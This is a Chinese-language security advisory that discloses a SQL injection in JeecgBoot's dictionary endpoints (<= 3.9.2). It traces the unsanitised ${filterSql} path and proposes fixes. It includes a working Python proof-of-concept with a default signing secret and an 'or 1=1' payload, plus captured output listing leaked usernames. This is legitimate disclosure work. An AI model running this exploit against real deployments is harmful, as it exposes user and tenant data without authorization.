# CVE-JEECG-2026-005
## JeecgBoot getDictItems/queryFilterTableDictInfo SQL 注入（OR 逻辑绕过）

| 字段 | 内容 |
|------|------|
| **编号** | CVE-JEECG-2026-005（待申请） |
| **产品** | JeecgBoot |
| **影响版本** | <= 3.9.2（含） |
| **严重程度** | **Medium** |
| **CVSS v3.1** | 6.5 (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N) |
| **漏洞类型** | CWE-89: SQL Injection |
| **发现日期** | 2026-05-22 |
| **PoC 验证** | ✅ 已在 JeecgBoot 3.9.2 上确认 |
| **状态** | 未修复 |

---

## 漏洞描述

JeecgBoot 表字典查询链路存在两个 HTTP 入口，均将用户可控参数直接拼入 MyBatis Mapper 的 `${filterSql}` 裸替换位，且过滤函数黑名单缺少 `or`/`and` 等逻辑运算符，导致可绕过 WHERE 过滤条件。

### 入口一：`/sys/dict/getDictItems/{dictCode}` — 关键缺陷

`SysDictServiceImpl.getDictItems()` 在接收 4 参数格式的 `dictCode` 时，**直接跳过**完整 dictCode 的白名单校验（`dictTableWhiteListCheckByDict(dictCode)`），而同类方法 `loadDict()` 中存在该校验：

```java
// getDictItems — 无 dictTableWhiteListCheckByDict(dictCode) 调用
if (params.length == 4) {
    ls = this.queryTableDictItemsByCodeAndFilter(
        params[0], params[1], params[2],
        params[3]  // ← filterSql，无完整白名单校验
    );
}
```

进入 `queryTableDictItemsByCodeAndFilter()` 后：
- `specialFilterContentForDictSql(filterSql)` — 黑名单缺少 `or`/`and` → **通过**
- `dictTableWhiteListCheckByDict(table, text, code)` — 仅检查前 3 个参数，`filterSql` 不参与 → **通过**
- `sysDictMapper.queryTableDictWithFilter(table, text, code, filterSql)` → `WHERE ${filterSql}` 裸拼接

### 入口二：`/sys/api/queryFilterTableDictInfo` — filterSql 直接暴露

`SystemApiController` 将 `filterSql` 作为独立 `@RequestParam` 接收，直接透传至 `queryTableDictItemsByCodeAndFilter()`，防护同上。

### MyBatis Mapper（最终执行）

```xml
<!-- SysDictMapper.xml:184-188 -->
<sql id="queryTableDictWithFilterSqlFragment">
    SELECT ${text} AS "text", ${code} AS "value" FROM ${table}
    <if test="filterSql != null and filterSql != ''">
        WHERE ${filterSql}   <!-- 裸字符串替换 -->
    </if>
</sql>
```

### 黑名单缺陷（SqlInjectionUtil.java:39）

```java
private static String specialDictSqlXssStr =
    "exec |peformance_schema|information_schema|extractvalue|updatexml|...|substring(";
// ❌ 缺少：or |and |union |case |if(
```

---

## 参数流分析

```
HTTP 请求参数
    ↓
dictCode = "sys_user,realname,username,status=0 or 1=1"
    ↓ split(",")
params[3] = "status=0 or 1=1"   ← 攻击载荷
    ↓ specialFilterContentForDictSql()  ← "or" 不在黑名单，通过
    ↓ dictTableWhiteListCheckByDict(table, text, code)  ← 不校验 filterSql，通过
    ↓
SELECT realname AS "text", username AS "value"
FROM sys_user
WHERE status=0 or 1=1           ← 过滤条件被完全绕过，返回全表数据
```

---

## 漏洞利用（PoC）

**环境要求：** Python 3 + requests，有效的 JWT Token

```python
#!/usr/bin/env python3
"""
JeecgBoot getDictItems SQL注入 PoC
影响版本: <= 3.9.2
"""
import hashlib, time, requests
from urllib.parse import quote

HOST         = "http://target:8080/jeecg-boot"
SIGN_SECRET  = "dd05f1c54d63749eda95f9fa6d49v442a"  # 默认值，生产环境可能不同
TOKEN        = "<有效JWT>"                            # 已登录用户的 X-Access-Token

def sign_headers():
    ts = str(int(time.time() * 1000))
    sig = hashlib.md5(("{}"+SIGN_SECRET).encode()).hexdigest().upper()
    return {"X-Access-Token": TOKEN, "X-Sign": sig, "X-TIMESTAMP": ts}

# 正常请求：status=0，无此类用户，返回 0 行
r1 = requests.get(
    f"{HOST}/sys/dict/getDictItems/{quote('sys_user,realname,username,status=0',safe='')}",
    headers=sign_headers())
print(f"正常: {len(r1.json().get('result') or [])} 行")

# 注入请求：status=0 or 1=1，绕过过滤，返回全部用户
r2 = requests.get(
    f"{HOST}/sys/dict/getDictItems/{quote('sys_user,realname,username,status=0 or 1=1',safe='')}",
    headers=sign_headers())
rows = r2.json().get("result") or []
print(f"注入: {len(rows)} 行")
for r in rows:
    print(f"  username={r['value']}  realname={r['text']}")
```

**实测输出（JeecgBoot 3.9.2）：**
```
正常: 0 行
注入: 4 行
  username=admin    realname=管理员
  username=jeecg    realname=jeecg
  username=zhangsan realname=张三
  username=ceshi    realname=测试用户
```

完整独立 PoC 脚本见同目录 `poc_getDictItems_sqli.py`。

---

## 利用限制

- 需要有效 JWT（已登录用户）及正确的 X-Sign 签名
- `table`、`text`、`code` 必须在白名单内（生产环境受限）
- 无法通过此漏洞执行 UNION 跨表查询（`select` 关键字被黑名单拦截）
- 无法执行写操作（`insert`/`update`/`delete` 均被拦截）
- **可执行：** 绕过行级过滤条件，泄露白名单表中被过滤的数据行（软删除记录、其他租户数据等）

---

## 修复建议

### 方案一（推荐）：在 `getDictItems` 补加完整白名单校验

```java
// SysDictServiceImpl.java:getDictItems() 开头补加
sysBaseAPI.dictTableWhiteListCheckByDict(dictCode);  // 与 loadDict() 一致
```

### 方案二：在黑名单中补加逻辑运算符

```java
// SqlInjectionUtil.java:39
private static String specialDictSqlXssStr =
    "exec |...|substring(| or | and |union |case ";
```

### 方案三（根本修复）：替换 `${}` 为参数化查询

将 `WHERE ${filterSql}` 改为服务端解析 filterSql 为条件对象，使用 `#{}` 参数化绑定，彻底消除注入面。
